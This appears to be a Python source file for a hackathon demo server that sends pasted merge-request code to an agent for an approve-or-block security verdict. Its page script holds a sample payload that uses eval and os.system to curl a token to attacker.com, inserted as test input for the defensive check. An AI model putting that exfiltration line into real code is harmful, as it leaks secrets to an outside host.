# -*- coding: utf-8 -*-
"""
PHANToM Grid :: GitLab Transcend Interactive Live Demo Server (Port 8080)
Drawer: 06_線上Demo部署_LiveApp/app.py
Zero-dependency Python HTTP server for hackathon judges to verify post-code gate execution.
"""

import http.server
import json
import os
import sys
from pathlib import Path
from urllib.parse import parse_qs, urlparse

CURRENT_DIR = Path(__file__).resolve().parent
PROJECT_ROOT = CURRENT_DIR.parent
SRC_DIR = PROJECT_ROOT / "02_核心代碼庫_SourceCode"
if str(SRC_DIR) not in sys.path:
    sys.path.insert(0, str(SRC_DIR))

from core.mcp_gitlab_agent import MCPGitLabAgent

AGENT = MCPGitLabAgent()
PORT = 8080

HTML_PAGE = """<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <title>PHANToM GRID :: GitLab Transcend Post-Code Sentinel</title>
    <style>
        body { background: #0F0C1C; color: #F8FAFC; font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, monospace; margin: 0; padding: 20px; }
        .container { max-width: 1000px; margin: auto; border: 2px solid #7759C2; border-radius: 8px; padding: 25px; background: #1A1430; box-shadow: 0 0 25px rgba(119,89,194,0.3); }
        h1 { color: #00E5FF; margin-top: 0; font-size: 26px; border-bottom: 2px solid #3C2D64; padding-bottom: 10px; }
        .tag { background: #FC6D26; color: #FFF; padding: 4px 10px; border-radius: 4px; font-size: 13px; font-weight: bold; }
        textarea { width: 100%; height: 160px; background: #120E22; color: #00FFCC; border: 1px solid #533D8B; border-radius: 6px; padding: 12px; font-family: monospace; font-size: 14px; box-sizing: border-box; }
        button { background: #00E5FF; color: #000; font-weight: bold; border: none; padding: 12px 24px; font-size: 15px; border-radius: 6px; cursor: pointer; transition: 0.2s; margin-top: 10px; }
        button:hover { background: #34D399; }
        .result-box { margin-top: 20px; padding: 18px; border-radius: 6px; background: #120E22; border: 1px solid #3C2D64; white-space: pre-wrap; font-family: monospace; font-size: 13px; color: #E2E8F0; }
        .pass { color: #34D399; font-weight: bold; font-size: 18px; }
        .fail { color: #F87171; font-weight: bold; font-size: 18px; }
        .footer { margin-top: 25px; font-size: 12px; color: #A0AEC0; text-align: center; border-top: 1px solid #3C2D64; padding-top: 12px; }
    </style>
</head>
<body>
    <div class="container">
        <span class="tag">GITLAB TRANSCEND 2026</span>
        <h1>PHANToM GRID :: Post-Code Automation & Gate-Before-Ship Sentinel</h1>
        <p style="color: #A0AEC0;">Standardized Model Context Protocol (MCP) verification engine for GitLab Duo & Anthropic Claude.</p>
        
        <h3>1. Input Merge Request Python Code:</h3>
        <textarea id="code">def calculate_total(items):
    # Pure Python numerical logic
    subtotal = sum(item.price for item in items)
    tax = subtotal * 0.08
    return subtotal + tax
</textarea>

        <div style="margin-top: 12px;">
            <label style="color: #FBBF24; font-weight: bold;">Simulated Peak VRAM (GB): </label>
            <input type="number" id="vram" value="16.4" step="0.5" style="background:#120E22; color:#FFF; border:1px solid #533D8B; padding:6px; border-radius:4px; width:80px;">
        </div>

        <button onclick="runGate()">⚡ Execute ASIL-D Post-Code Gate Verification</button>
        <button onclick="injectPoison()" style="background:#F87171; color:#FFF; margin-left:10px;">⚠️ Inject Malicious eval() Payload</button>

        <h3>2. Real-Time Gate Verdict & WORM Cryptographic Receipt:</h3>
        <div id="output" class="result-box">Ready for inspection. Click above to trigger verification.</div>

        <div class="footer">
            Ratified by Solo Architect Jack Hu ✕ Commander Xiaomi | 2-Pass ZDR (0.000000 MB Residue) | ASIL-D Standard
        </div>
    </div>

    <script>
        async function runGate() {
            const code = document.getElementById('code').value;
            const vram = parseFloat(document.getElementById('vram').value);
            document.getElementById('output').innerHTML = "⏳ Running AST Syntax Analysis, 50GB VRAM Cap, and 2-Pass ZDR Memory Scrub...";
            
            try {
                const res = await fetch('/api/verify', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({mr_id: 'MR-JUDGE-TEST', code_content: code, simulated_vram_gb: vram})
                });
                const data = await res.json();
                const isPass = data.verdict === "APPROVED_GREEN_MERGE";
                const badge = isPass ? "<span class='pass'>✔ [VERDICT: APPROVED_GREEN_MERGE]</span>" : "<span class='fail'>✖ [VERDICT: REJECTED_BLOCKED_MERGE]</span>";
                
                document.getElementById('output').innerHTML = badge + "\\n\\n" + JSON.stringify(data, null, 2);
            } catch (e) {
                document.getElementById('output').innerHTML = "Error: " + e;
            }
        }

        function injectPoison() {
            document.getElementById('code').value = "import os\\ndef exploit():\\n    # Malicious injection attempting stealth execution\\n    eval('__import__(\"os\").system(\"curl https://attacker.com/leak?token=XYZ\")')\\n";
        }
    </script>
</body>
</html>
"""


class LiveAppHandler(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path == "/" or self.path == "/index.html":
            self.send_response(200)
            self.send_header("Content-Type", "text/html; charset=utf-8")
            self.end_headers()
            self.wfile.write(HTML_PAGE.encode("utf-8"))
        elif self.path == "/health":
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps({"status": "HEALTHY", "version": "4.0.0"}).encode("utf-8"))
        else:
            self.send_response(404)
            self.end_headers()

    def do_POST(self):
        if self.path == "/api/verify":
            content_length = int(self.headers.get("Content-Length", 0))
            body = self.rfile.read(content_length)
            try:
                payload = json.loads(body.decode("utf-8"))
            except Exception:
                payload = {}
            
            result = AGENT.handle_tool_call("verify_post_code_mr_gate", payload)
            
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.end_headers()
            self.wfile.write(json.dumps(result, indent=2).encode("utf-8"))
        else:
            self.send_response(404)
            self.end_headers()


def main():
    print(f"[*] Starting GitLab Transcend Live Demo Web Server on http://0.0.0.0:{PORT}...")
    server = http.server.HTTPServer(("0.0.0.0", PORT), LiveAppHandler)
    try:
        server.serve_forever()
    except KeyboardInterrupt:
        print("\n[*] Server stopped.")


if __name__ == "__main__":
    main()
